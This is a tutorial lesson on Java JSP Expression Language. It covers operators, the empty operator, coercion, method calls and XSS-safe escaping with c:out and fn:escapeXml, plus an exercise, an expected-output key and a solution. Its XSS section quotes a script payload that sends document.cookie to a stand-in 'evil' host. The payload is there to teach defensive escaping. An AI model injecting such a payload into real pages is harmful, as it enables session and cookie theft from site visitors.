---
title: EL operators, empty, coercion and escaping
description: Arithmetic, relational and logical operators and their word forms, the empty operator, type coercion rules, method invocation, and why raw ${} output is an XSS risk.
minutes: 12
objectives:
  - Use EL operators including the word forms eq/ne/lt/gt/and/or/not
  - Predict the result of empty and of EL coercion on strings and nulls
  - Explain why ${userInput} is unsafe and how c:out and fn:escapeXml fix it
---

## Explain it like I'm 10

EL can do small calculations and checks right in the page: add numbers, compare things, combine "and"/"or" conditions, and ask "is this empty?". It also quietly converts types, so text "5" can act like the number 5. One important warning: EL prints values exactly as they are, so a visitor's sneaky text could turn into real code in the page.

Think of a calculator that also understands words: you can type "3 gt 2" instead of "3 > 2" and it still says true. The "empty" button tells you if a box has nothing in it: no box, a blank note, or a box with zero things.

Tiny example: ${2 + 3} shows 5. ${"5" + 1} shows 6, because "5" is turned into a number. ${empty cart} is true when cart is missing or has 0 items. If a name is <script>steal()</script> and you print it raw, the browser runs it; printing it escaped shows harmless text.

Words to know:
- **Operator**: a symbol or word that does something, like +, ==, and, gt, not.
- **empty**: an operator that is true for missing values, blank text, and empty lists or maps.
- **Coercion**: EL automatically converting one type into another, such as text into a number.
- **Escaping**: turning special characters like < into safe codes like &lt; so they show as text.
- **XSS**: cross-site scripting, an attack where injected text runs as script in someone's browser.


## Operators

| Category | Operators | Notes |
|---|---|---|
| Arithmetic | `+ - * / div % mod` | `/` is always floating-point division: `${7/2}` → `3.5`. **`+` never concatenates**: `${'1' + '2'}` → `3`; `${'a' + 1}` → error |
| Relational | `== eq`, `!= ne`, `< lt`, `> gt`, `<= le`, `>= ge` | word forms exist because `<` breaks XML-syntax JSPs. `==` on strings uses `equals` |
| Logical | `&& and`, `\|\| or`, `! not` | short-circuit |
| Conditional | `a ? b : c` | |
| `empty` | `empty x` | true for `null`, `""`, empty array/`Collection`/`Map`. **Not** for `0` or `" "` |
| String concat (EL 3.0) | `+=` | `${first += ' ' += last}` |
| Collections (EL 3.0) | lambdas, `stream()` | `${books.stream().filter(b -> b.price lt 10).toList()}` |

Precedence: `[] .` → `()` → unary `- not ! empty` → `* / div % mod` → `+ -` → comparisons →
`== !=` → `&&` → `||` → `?:` → `->` (lambda) → `;`.

## Coercion

EL coerces aggressively: `${param.page + 1}` works because `"2"` becomes `2` (a `Long`).
`${null + 1}` → `1` (null → 0). `${null == ''}` → `false`, but `${empty null}` and `${empty ''}`
are both `true` — which is why `empty` is the idiom for "nothing to show". `${'true' and x}` works
(string → boolean). Comparing a `Long` to an `Integer` with `==` is fine — both are coerced.

## Method invocation

Since EL 2.2 you may call any public method: `${books.size()}`, `${user.hasRole('ADMIN')}`,
`${fn:length(books)}` for the older function style. Keep it to **queries**; calling
`${cart.clear()}` from a view is possible and is the kind of thing that makes reviewers remove
EL method calls entirely.

## Escaping and XSS

`${comment.text}` writes the value **verbatim**. If the text is
`<script>document.location='http://evil/?c='+document.cookie</script>`, the browser runs it.
JSP EL does **not** escape by default (unlike Thymeleaf's `th:text` or React's JSX).

Safe forms:

```jsp
<c:out value="${comment.text}"/>                 <%-- escapeXml="true" by default --%>
${fn:escapeXml(comment.text)}                    <%-- function form --%>
<c:out value="${html}" escapeXml="false"/>       <%-- only for trusted, already-sanitised markup --%>
```

`c:out` escapes exactly five characters: `<` `>` `&` `'` `"`. That is enough for element content
and quoted attributes; it is **not** enough inside `<script>`, inside `onclick=""`, in a URL
(`href="${x}"` → use `<c:url>` + `fn:escapeXml`), or in CSS — those contexts need their own
encoders (OWASP Java Encoder `Encode.forJavaScript`, etc.).

```java run
import java.util.*;

public class EscapeDemo {
    /** What <c:out> does: the five XML special characters. */
    static String escapeXml(String s) {
        StringBuilder b = new StringBuilder();
        for (char c : s.toCharArray()) {
            switch (c) {
                case '<': b.append("&lt;"); break;
                case '>': b.append("&gt;"); break;
                case '&': b.append("&amp;"); break;
                case '"': b.append("&#034;"); break;
                case '\'': b.append("&#039;"); break;
                default: b.append(c);
            }
        }
        return b.toString();
    }
    /** EL's `empty` operator */
    static boolean empty(Object v) {
        if (v == null) return true;
        if (v instanceof String) return ((String) v).isEmpty();
        if (v instanceof Collection) return ((Collection<?>) v).isEmpty();
        if (v instanceof Map) return ((Map<?, ?>) v).isEmpty();
        if (v instanceof Object[]) return ((Object[]) v).length == 0;
        return false;                 // numbers, booleans, beans: never empty
    }

    public static void main(String[] args) {
        String payload = "<script>alert('x')</script> & \"quotes\"";
        System.out.println("${text}        -> " + payload);
        System.out.println("<c:out value=> -> " + escapeXml(payload));

        Object[] samples = {null, "", " ", 0, List.of(), Map.of("a", 1), new Object[0], false};
        String[] labels  = {"null", "\"\"", "\" \"", "0", "List.of()", "Map{a=1}", "Object[0]", "false"};
        for (int i = 0; i < samples.length; i++)
            System.out.println("empty " + labels[i] + " = " + empty(samples[i]));

        System.out.println("${7/2} = " + (7 / 2.0) + "   ${7 div 2} same   ${7 mod 2} = " + (7 % 2));
        System.out.println("${'1' + '2'} = " + (Long.parseLong("1") + Long.parseLong("2")) + " (coercion, not concat)");
    }
}
```

## Exercise: an EL mini-evaluator for operators

Evaluate a tiny subset: a single binary expression `${left OP right}` where operands are integer
literals, quoted strings `'abc'`, `null`, or variable names looked up in `vars`; OP is one of
`+ - * / eq ne lt gt`. Apply EL coercion: for arithmetic, `null` → 0, strings → numbers; `/` is
floating point; `eq`/`ne` compare after coercing to the other operand's type (string vs number →
number). Also support the unary `${empty x}`.

```java exercise id=el-operators
import java.util.*;

public class Main {
    static Map<String, Object> vars = new HashMap<>();

    static Object operand(String tok) {
        tok = tok.trim();
        if (tok.equals("null")) return null;
        if (tok.startsWith("'")) return tok.substring(1, tok.length() - 1);
        if (tok.matches("-?\\d+")) return Long.parseLong(tok);
        return vars.get(tok);
    }
    static double num(Object v) {            // EL coercion to number
        // TODO: null -> 0, Number -> doubleValue, String -> parse ("" -> 0)
        return 0;
    }
    static boolean empty(Object v) {
        // TODO: null, "", empty Collection/Map -> true; else false
        return false;
    }
    static String eval(String expr) {
        String inner = expr.substring(2, expr.length() - 1).trim();
        if (inner.startsWith("empty ")) return String.valueOf(empty(operand(inner.substring(6))));
        String[] t = inner.split(" ");
        Object l = operand(t[0]), r = operand(t[2]);
        String op = t[1];
        // TODO: implement + - * / (format: integer if whole for + - *, always decimal for /)
        //       eq / ne: if either is a Number -> compare num(); else Objects.equals
        //       lt / gt: numeric
        return "?";
    }

    public static void main(String[] args) {
        vars.put("page", "2"); vars.put("count", 3L); vars.put("name", "ann"); vars.put("list", List.of());
        String[] tests = {"${page + 1}", "${null + 1}", "${'1' + '2'}", "${7 / 2}", "${count * 2}",
                          "${page eq 2}", "${name eq 'ann'}", "${name ne 'bob'}", "${count gt page}",
                          "${empty list}", "${empty name}", "${empty missing}", "${empty count}"};
        for (String s : tests) System.out.println(s + " = " + eval(s));
    }
}
```

```text expect id=el-operators
${page + 1} = 3
${null + 1} = 1
${'1' + '2'} = 3
${7 / 2} = 3.5
${count * 2} = 6
${page eq 2} = true
${name eq 'ann'} = true
${name ne 'bob'} = true
${count gt page} = true
${empty list} = true
${empty name} = false
${empty missing} = true
${empty count} = false
```

```java solution id=el-operators
import java.util.*;

public class Main {
    static Map<String, Object> vars = new HashMap<>();

    static Object operand(String tok) {
        tok = tok.trim();
        if (tok.equals("null")) return null;
        if (tok.startsWith("'")) return tok.substring(1, tok.length() - 1);
        if (tok.matches("-?\\d+")) return Long.parseLong(tok);
        return vars.get(tok);
    }
    static double num(Object v) {
        if (v == null) return 0;
        if (v instanceof Number) return ((Number) v).doubleValue();
        String s = v.toString().trim();
        return s.isEmpty() ? 0 : Double.parseDouble(s);
    }
    static boolean empty(Object v) {
        if (v == null) return true;
        if (v instanceof String) return ((String) v).isEmpty();
        if (v instanceof Collection) return ((Collection<?>) v).isEmpty();
        if (v instanceof Map) return ((Map<?, ?>) v).isEmpty();
        return false;
    }
    static String whole(double d) { return d == Math.rint(d) ? String.valueOf((long) d) : String.valueOf(d); }
    static String eval(String expr) {
        String inner = expr.substring(2, expr.length() - 1).trim();
        if (inner.startsWith("empty ")) return String.valueOf(empty(operand(inner.substring(6))));
        String[] t = inner.split(" ");
        Object l = operand(t[0]), r = operand(t[2]);
        String op = t[1];
        switch (op) {
            case "+": return whole(num(l) + num(r));
            case "-": return whole(num(l) - num(r));
            case "*": return whole(num(l) * num(r));
            case "/": return String.valueOf(num(l) / num(r));
            case "lt": return String.valueOf(num(l) < num(r));
            case "gt": return String.valueOf(num(l) > num(r));
            case "eq": case "ne": {
                boolean eq = (l instanceof Number || r instanceof Number) ? num(l) == num(r) : Objects.equals(l, r);
                return String.valueOf(op.equals("eq") ? eq : !eq);
            }
            default: return "?";
        }
    }

    public static void main(String[] args) {
        vars.put("page", "2"); vars.put("count", 3L); vars.put("name", "ann"); vars.put("list", List.of());
        String[] tests = {"${page + 1}", "${null + 1}", "${'1' + '2'}", "${7 / 2}", "${count * 2}",
                          "${page eq 2}", "${name eq 'ann'}", "${name ne 'bob'}", "${count gt page}",
                          "${empty list}", "${empty name}", "${empty missing}", "${empty count}"};
        for (String s : tests) System.out.println(s + " = " + eval(s));
    }
}
```

## Interview check

- **What does `${empty x}` return for `0`, `" "` and an empty list?**
  > `false`, `false`, `true`. `empty` is true only for null, empty string, and empty array/Collection/Map — numbers and whitespace strings are not empty.
- **Why does `${'1' + '2'}` give `3`?**
  > `+` is arithmetic only in EL; both strings are coerced to numbers. Concatenate with `+=` (EL 3.0) or just put the expressions side by side in template text.
- **Is `${param.comment}` safe to render?**
  > No — EL does not HTML-escape. Wrap in `<c:out value="${param.comment}"/>` or `${fn:escapeXml(...)}`. Even then, that escaping is only correct in HTML element/attribute context, not inside scripts or URLs.
- **Why do `gt`, `lt`, `and`, `or` exist alongside `> < && ||`?**
  > For JSP documents written in XML syntax (`.jspx`) where `<` and `&` are illegal in text, and for readability in attribute values.
- **`${a == b}` on two strings — identity or equality?**
  > Equality: EL coerces and calls `equals` (and `compareTo` for `Comparable`s where applicable). Unlike Java's `==` on references.
